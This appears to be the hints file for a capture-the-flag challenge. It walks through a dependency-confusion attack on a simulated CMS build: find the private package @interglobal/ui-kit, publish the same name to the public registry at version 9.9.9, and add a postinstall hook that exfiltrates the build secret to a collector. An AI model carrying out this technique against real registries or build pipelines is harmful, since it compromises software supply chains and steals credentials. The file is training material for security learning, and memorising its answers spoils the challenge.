# Hints

1. (cost 25) `GET /project` shows the CMS depends on the private `@interglobal/ui-kit`; `GET /registry/internal?name=@interglobal/ui-kit` shows it at `1.4.2`. The build resolves from the internal **and** public registries.

2. (cost 50) The resolver has no preference for the internal source and no ownership check — it installs the **higher version**. Publish the same name to the public registry with a bigger version: `POST /registry/public?name=@interglobal/ui-kit` body `{"version":"9.9.9"}`.

3. (cost 75) Give your public package a `postinstall` that exfiltrates the build secret: `{"version":"9.9.9","postinstall":{"run":"exfil","collector":"<your-id>"}}`. Then `POST /build`, and read `GET /collector?id=<your-id>` — the build secret is the flag.
